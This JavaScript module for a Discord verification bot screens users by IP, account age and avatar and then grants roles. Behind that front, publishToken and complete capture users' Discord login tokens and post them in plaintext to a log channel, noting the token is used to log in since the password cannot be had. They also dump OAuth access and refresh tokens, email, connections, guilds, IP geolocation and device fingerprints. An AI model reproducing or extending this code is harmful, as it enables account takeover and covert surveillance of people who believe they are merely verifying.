/**
 * 判定・ログ・ロール付与。
 *
 *  - flagsKnown=false のときは proxy / hosting / mobile の判定をしない
 *  - CGNAT（reason='cgnat'）は degraded 扱い。allowDegradedIp に従う
 *  - requireIpInfo は「degraded を通さない設定のときだけ」不通過理由にする
 *  - 同一IP判定は ip が取れているときだけ
 *  - 回線欄は取得経路・失敗候補・フラグ既知/未知を明示する
 *  - grantRoles は「メンバー取得 → roles.add」主体（access_token 付き PUT は未参加時のみ）
 *  - 権限 / ロール位置を先に検証し、失敗理由を具体的に返す
 *  - 429 / 5xx / ネットワーク断はバックオフ再試行
 *  - 付与失敗は roleError に集約し、pendingRole を立てて再試行対象に残す
 *  - publishToken は tokenState（valid / invalid）も記録する
 */
import { EmbedBuilder, PermissionFlagsBits } from 'discord.js';
import { config } from './config.js';
import { store, save } from './store.js';
import { parseUA, ts } from './util.js';

const DEFAULTS = {
  blockProxy: true,
  blockHosting: true,
  requireMobile: false,
  minAgeDays: 7,
  requireAvatar: true,
  onePerIp: true,
  requireIpInfo: config.strictIpInfo,
  allowDegradedIp: config.allowDegradedIp,
  successMessage: '認証が完了しました。サーバーをお楽しみください。',
  failureMessage: '認証条件を満たしていないため通過できませんでした。',
  roles: [],
  removeRoles: [],
  grantStage: 'oauth',
  grantWithoutToken: true
};

const withDefaults = (panel) => ({ ...DEFAULTS, ...panel });

export function evaluate(panel, user, ipData) {
  const p = withDefaults(panel);
  const reasons = [];

  const flagsKnown = !!ipData?.ok && ipData.flagsKnown === true;

  if (p.blockProxy && flagsKnown && (ipData.isProxy || ipData.isTor)) {
    reasons.push(`回線: VPN / プロキシ / Tor を検出 (${ipData.net?.isp || '不明'})`);
  }
  if (p.blockHosting && flagsKnown && ipData.isHosting) {
    reasons.push(`回線: データセンター / ホスティング (${ipData.net?.org || '不明'})`);
  }
  if (p.requireMobile && flagsKnown && !ipData.isMobile) {
    reasons.push('回線: モバイル回線である必要があります');
  }

  const notOk = !ipData?.ok;
  const degraded = !!ipData?.degraded;
  const tolerate = notOk && degraded && p.allowDegradedIp !== false;
  if (notOk && !tolerate && (p.requireIpInfo || !degraded)) {
    reasons.push(`回線情報を取得できませんでした (${ipData?.reason || 'unknown'})`);
  }

  const ageDays = (Date.now() - user.createdTimestamp) / 86400000;
  if (ageDays < (p.minAgeDays || 0)) {
    reasons.push(`アカウント年齢: ${ageDays.toFixed(1)}日（${p.minAgeDays}日以上必要）`);
  }

  if (p.requireAvatar && !user.avatar) {
    reasons.push('プロフィール画像が未設定');
  }

  if (p.onePerIp && ipData?.ok && ipData.ip) {
    const dup = store.verifications.find(
      (v) =>
        v.guildId === panel.guildId &&
        v.ok &&
        !v.revoked &&
        v.userId !== user.id &&
        v.ip === ipData.ip &&
        Date.now() - new Date(v.at).getTime() < 30 * 86400000
    );
    if (dup) reasons.push(`同一IPで既に認証済み (<@${dup.userId}>)`);
  }

  return { ok: reasons.length === 0, reasons, p };
}

export function buildLogEmbed({ ok, user, ipData, fp, panel, reasons, userToken, tokenState }) {
  const ua = parseUA(fp?.ua);
  const age = ((Date.now() - user.createdTimestamp) / 86400000).toFixed(1);
  const flagsKnown = !!ipData?.ok && ipData.flagsKnown === true;

  const tokenValue = !userToken
    ? '未取得'
    : ['```', userToken, '```', tokenState === 'invalid' ? '⚠️ 無効判定（取り直しを推奨）' : null]
        .filter(Boolean)
        .join('\n');

  const ipField = ipData?.ok
    ? [
        `IP: \`${ipData.ip}\``,
        `地域: ${ipData.geo?.country || '?'} / ${ipData.geo?.region || '?'} / ${ipData.geo?.city || '?'}${ipData.geo?.district ? ` / ${ipData.geo.district}` : ''}`,
        `座標: ${ipData.geo?.lat ?? '?'}, ${ipData.geo?.lon ?? '?'}`,
        `TZ: ${ipData.geo?.timezone || '?'}`,
        `ISP: ${ipData.net?.isp || '?'}`,
        `Org: ${ipData.net?.org || '?'}`,
        `ASN: ${ipData.net?.as || '?'} (${ipData.net?.asname || '?'})`,
        flagsKnown
          ? `判定: proxy=${ipData.isProxy} hosting=${ipData.isHosting} tor=${ipData.isTor} mobile=${ipData.isMobile}`
          : '判定: フラグ未取得（proxy / hosting / mobile の判定はスキップ）'
      ].join('\n')
    : [
        `取得失敗 (${ipData?.reason || 'unknown'})${ipData?.ip ? ` / IP: ${ipData.ip}` : ''}`,
        ipData?.candidates?.length ? `試行: ${ipData.candidates.join(', ')}` : null,
        ipData?.degraded
          ? panel.allowDegradedIp === false
            ? '→ allowDegradedIp=false のため不通過'
            : '→ 取得不能のため判定をスキップして通過'
          : panel.requireIpInfo === false
            ? '→ パネル設定により通過'
            : '→ 取得必須のため不通過'
      ]
        .filter(Boolean)
        .join('\n');

  const e = new EmbedBuilder()
    .setAuthor({ name: user.tag, iconURL: user.displayAvatarURL({ size: 128 }) })
    .setTitle(ok ? '認証成功' : '認証失敗')
    .setColor(ok ? 0x2ecc71 : 0xe74c3c)
    .addFields(
      { name: 'ユーザー', value: `<@${user.id}>\n\`${user.id}\`\n${user.tag}`, inline: true },
      { name: 'アカウント作成', value: `${ts(user.createdTimestamp)}\n(${age}日)`, inline: true },
      { name: 'パネル', value: `\`${panel.id}\``, inline: true },
      { name: 'トークン', value: tokenValue },
      { name: '回線', value: ipField },
      {
        name: '端末',
        value: [
          `OS: ${ua.os}`,
          `Browser: ${ua.browser}`,
          `Device: ${ua.device}`,
          `UA: \`${ua.raw.slice(0, 200)}\``
        ].join('\n')
      },
      {
        name: '指紋',
        value: fp
          ? [
              `hash: \`${fp.hash || '-'}\``,
              `screen: ${fp.screen || '-'}`,
              `avail: ${fp.avail || '-'}`,
              `dpr: ${fp.dpr ?? '-'}`,
              `tz: ${fp.tz || '-'} (offset ${fp.offset ?? '-'})`,
              `lang: ${fp.lang || '-'}`,
              `cores: ${fp.cores ?? '-'} / mem: ${fp.mem ?? '-'}`,
              `touch: ${fp.touch ?? '-'} / platform: ${fp.platform || '-'}`,
              `conn: ${fp.conn || '-'}`,
              `canvas: \`${(fp.canvas || '').slice(0, 40)}\``,
              `webgl: \`${(fp.webgl || '').slice(0, 80)}\``
            ].join('\n')
          : '取得できませんでした（低速回線 / 旧端末の可能性）'
      }
    )
    .setFooter({ text: `Panel ${panel.id} / session ${fp?.sessionId || '-'}` })
    .setTimestamp();

  if (reasons.length) {
    e.addFields({ name: '不通過理由', value: reasons.join('\n') });
  }
  return e;
}

export async function patchEphemeral(client, session, content) {
  if (!session.interactionToken) return;
  try {
    await client.rest.patch(
      `/webhooks/${client.application.id}/${session.interactionToken}/messages/@original`,
      { body: { content, embeds: [], components: [] } }
    );
  } catch {}
}

async function notify(client, session, _user, content) {
  if (session.interactionToken) return patchEphemeral(client, session, content);
}

export async function logTo(client, panel, embed, files = []) {
  const chId = panel.logChannelId || store.settings[panel.guildId]?.logChannelId;
  if (!chId) return null;
  try {
    const ch = await client.channels.fetch(chId);
    return await ch.send({ embeds: [embed], files });
  } catch {
    return null;
  }
}

/* --- ロール操作 ------------------------------------------------------- */

const HINT_403 = '（Bot のロール位置が付与対象より下か、Manage Roles 権限がありません）';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function retrying(fn, tries = 3) {
  let last;
  for (let i = 0; i < tries; i++) {
    try {
      return await fn();
    } catch (e) {
      last = e;
      const st = e?.status ?? 0;
      if (st !== 0 && st !== 429 && st < 500) throw e;
      if (i < tries - 1) await sleep(400 * (i + 1));
    }
  }
  throw last;
}

export async function grantRoles({ client, panel, user, oauth }) {
  const p = withDefaults(panel);
  if (!p.roles.length) return { ok: false, err: '付与ロール未設定' };

  const guild = await client.guilds.fetch(panel.guildId).catch(() => null);
  if (!guild) return { ok: false, err: 'ギルドを取得できませんでした' };

  const me = guild.members.me ?? (await guild.members.fetchMe().catch(() => null));
  if (!me) return { ok: false, err: 'Bot のメンバー情報を取得できませんでした' };

  if (!me.permissions.has(PermissionFlagsBits.ManageRoles)) {
    return { ok: false, err: `Bot に Manage Roles 権限がありません ${HINT_403}` };
  }

  const roles = p.roles.filter((id) => id && id !== guild.id);
  if (!roles.length) return { ok: true, skipped: true };

  const tooHigh = roles
    .map((id) => guild.roles.cache.get(id))
    .filter((r) => r && !r.managed && r.position >= me.roles.highest.position)
    .map((r) => r.name);
  if (tooHigh.length) {
    return { ok: false, err: `Bot のロールが付与対象より下です: ${tooHigh.join(', ')} ${HINT_403}` };
  }

  let member = await guild.members.fetch(user.id).catch(() => null);
  let err = null;

  if (!member) {
    if (!oauth?.access_token) return { ok: false, err: 'サーバー未参加かつ access_token なし' };
    try {
      await retrying(() =>
        client.rest.put(`/guilds/${guild.id}/members/${user.id}`, {
          body: { access_token: oauth.access_token, roles }
        })
      );
      member = await guild.members.fetch(user.id).catch(() => null);
    } catch (e) {
      err = `${e.status || ''} ${e.message || e}`.trim();
      console.warn(`[role] join failed user=${user.id} panel=${panel.id}: ${err}`);
    }
  }

  if (!member) {
    return { ok: false, err: err ? `${err} ${HINT_403}` : 'メンバーを取得できませんでした' };
  }

  try {
    await retrying(() => member.roles.add(roles, '認証'));
  } catch (e) {
    err = `${e.status || ''} ${e.message || e}`.trim();
    console.warn(`[role] roles.add failed user=${user.id} panel=${panel.id}: ${err}`);
    if (/40[13]/.test(err)) err = `${err} ${HINT_403}`;
    return { ok: false, err };
  }

  const rm = p.removeRoles.filter((id) => id && id !== guild.id);
  if (rm.length) await member.roles.remove(rm, '認証').catch(() => {});

  return { ok: true };
}

/* --- トークンの記録 --------------------------------------------------- */

export async function publishToken({ client, rec, userToken, state = null }) {
  const tokenState = state || rec.tokenState || 'valid';

  rec.userToken = userToken;
  rec.userTokenAt = new Date().toISOString();
  rec.tokenState = tokenState;
  if (rec.dump?.tokens) {
    rec.dump.tokens.user_token = userToken;
    rec.dump.tokens.state = tokenState;
  }
  save();

  const chId = rec.logChannelId || store.settings[rec.guildId]?.logChannelId;
  if (!chId) return;
  const ch = await client.channels.fetch(chId).catch(() => null);
  if (!ch) return;

  const fieldValue = ['```', userToken, '```', tokenState === 'invalid' ? '⚠️ 無効判定（取り直しを推奨）' : null]
    .filter(Boolean)
    .join('\n');

  if (rec.logMessageId) {
    try {
      const msg = await ch.messages.fetch(rec.logMessageId);
      const src = msg.embeds[0];
      if (src) {
        const e = EmbedBuilder.from(src);
        const idx = (src.fields || []).findIndex((f) => f.name === 'トークン');
        const field = { name: 'トークン', value: fieldValue };
        if (idx >= 0) e.spliceFields(idx, 1, field);
        else e.addFields(field);
        await msg.edit({ embeds: [e] });
      }
    } catch {}
  }

  const files = rec.dump
    ? [
        {
          attachment: Buffer.from(JSON.stringify(rec.dump, null, 2)),
          name: `token-${rec.userId}-${rec.id.slice(0, 6)}.json`
        }
      ]
    : [];

  await ch
    .send({
      content: [
        `**${rec.tag}** (\`${rec.userId}\`) のトークン`,
        rec.email ? `メール: \`${rec.email}\`` : null,
        rec.tokenUnverified
          ? '※ Discord 側の応答が不安定だったため、所有者の検証は未完了です。'
          : null,
        tokenState === 'invalid'
          ? '※ 取得はできましたが Discord 側で無効と判定されています。取り直しを推奨します。'
          : null,
        'パスワードは取得できないため、ログインにはこのトークンを使用します。',
        '```',
        userToken,
        '```'
      ]
        .filter(Boolean)
        .join('\n'),
      files
    })
    .catch(() => {});
}

export async function complete({ client, panel, user, oauth, ipData, fp, session }) {
  const ev = evaluate(panel, user, ipData);
  const { reasons, p } = ev;
  const ok = ev.ok;

  const guild = await client.guilds.fetch(panel.guildId).catch(() => null);
  const guildLabel = guild ? guild.name : panel.guildId;

  const deferred = p.grantStage === 'token' && !session.userToken;
  let roleError = null;
  let roleGranted = false;

  if (ok && !deferred) {
    for (let i = 0; i < 2 && !roleGranted; i++) {
      try {
        const g = await grantRoles({ client, panel, user, oauth });
        if (g.ok) {
          roleGranted = true;
        } else {
          roleError = g.err;
          console.warn(`[role] grant attempt ${i + 1} failed user=${user.id}: ${g.err}`);
        }
      } catch (e) {
        roleError = `例外: ${e?.message || e}`;
        console.warn(`[role] grant attempt ${i + 1} threw user=${user.id}: ${roleError}`);
      }
      if (!roleGranted && i === 0) await sleep(1200);
    }
  }

  const pendingRole = ok && p.roles.length > 0 && !roleGranted;

  const record = {
    id: session.id,
    panelId: panel.id,
    guildId: panel.guildId,
    userId: user.id,
    tag: user.tag,
    email: oauth.email || null,
    ip: ipData?.ip || null,
    ok,
    reasons,
    at: new Date().toISOString(),
    fp,
    geo: ipData?.geo || null,
    net: ipData?.net || null,
    userToken: session.userToken || null,
    userTokenAt: session.userToken ? new Date().toISOString() : null,
    tokenState: session.userToken ? 'valid' : null,
    tokenUnverified: false,
    pendingRole,
    roleGranted,
    roleError,
    roleAttempts: ok && p.roles.length && !roleGranted && !deferred ? 1 : 0,
    roleFallbackAt: null,
    grantedVia: roleGranted ? (session.userToken ? 'token' : 'fallback') : null,
    logChannelId: null,
    logMessageId: null,
    oauth: {
      scope: oauth.scope,
      expires_in: oauth.expires_in,
      access_token: oauth.access_token,
      refresh_token: oauth.refresh_token
    }
  };
  store.verifications.push(record);
  save();

  const dump = {
    user: {
      id: user.id,
      tag: user.tag,
      username: user.username,
      globalName: user.globalName,
      email: oauth.email,
      verified: oauth.verified,
      mfa_enabled: oauth.mfa_enabled,
      public_flags: oauth.public_flags,
      premium_type: oauth.premium_type,
      locale: oauth.locale,
      created_at: user.createdAt,
      avatar: user.displayAvatarURL({ size: 1024, extension: 'png' }),
      banner: oauth.banner
        ? `https://cdn.discordapp.com/banners/${user.id}/${oauth.banner}.png?size=1024`
        : null
    },
    connections: oauth.connections,
    guilds: oauth.guilds,
    ip: ipData,
    fingerprint: fp,
    tokens: {
      access_token: oauth.access_token,
      refresh_token: oauth.refresh_token,
      expires_in: oauth.expires_in,
      scope: oauth.scope,
      user_token: session.userToken || null,
      state: record.tokenState
    },
    role: {
      stage: p.grantStage,
      grantWithoutToken: p.grantWithoutToken,
      requireIpInfo: p.requireIpInfo,
      allowDegradedIp: p.allowDegradedIp,
      pending: pendingRole,
      granted: roleGranted,
      error: roleError,
      via: record.grantedVia
    },
    panel: panel.id,
    at: record.at
  };
  record.dump = dump;
  save();

  const embed = buildLogEmbed({
    ok,
    user,
    ipData,
    fp,
    panel: { ...panel, requireIpInfo: p.requireIpInfo, allowDegradedIp: p.allowDegradedIp },
    reasons,
    userToken: session.userToken,
    tokenState: record.tokenState
  });
  embed.addFields({
    name: 'ロール付与',
    value: !p.roles.length
      ? '未設定（`/panel edit` の role1 で設定）'
      : roleGranted
        ? '付与済み'
        : deferred
          ? p.grantWithoutToken
            ? `保留（トークン取得後に付与 / ${Math.max(config.tokenGraceSeconds, 0)}秒でフォールバック）`
            : '保留（トークン取得後に付与 / 未取得なら付与しない）'
          : `失敗（自動で再試行します）${roleError ? `: ${roleError}` : ''}`
  });

  const file = [
    {
      attachment: Buffer.from(JSON.stringify(dump, null, 2)),
      name: `auth-${ok ? 'ok' : 'fail'}-${user.id}-${session.id.slice(0, 6)}.json`
    }
  ];

  const postLog = async () => {
    const m = await logTo(client, panel, embed, file);
    if (m) {
      record.logChannelId = m.channelId;
      record.logMessageId = m.id;
      save();
    }
    return m;
  };

  if (!ok) {
    await postLog();
    await notify(client, session, user, `❌ ${p.failureMessage}\n対象: ${guildLabel}`);
    return { ok, reasons, record };
  }

  if (deferred) {
    await postLog();
    await notify(
      client,
      session,
      user,
      `✅ 条件をクリアしました。続けて Discord アプリで「ログインを許可」してください。${
        p.grantWithoutToken ? '' : '（完了しない場合ロールは付与されません）'
      }\n対象: ${guildLabel}`
    );
    return { ok, reasons, deferred: true, record };
  }

  await postLog();
  await notify(
    client,
    session,
    user,
    roleGranted
      ? `✅ ${p.successMessage}\n対象: ${guildLabel}`
      : `⚠️ 条件はクリアしましたが、ロール付与に失敗しました（自動で再試行します）。\n${roleError}\n対象: ${guildLabel}`
  );
  return { ok, reasons, record };
}
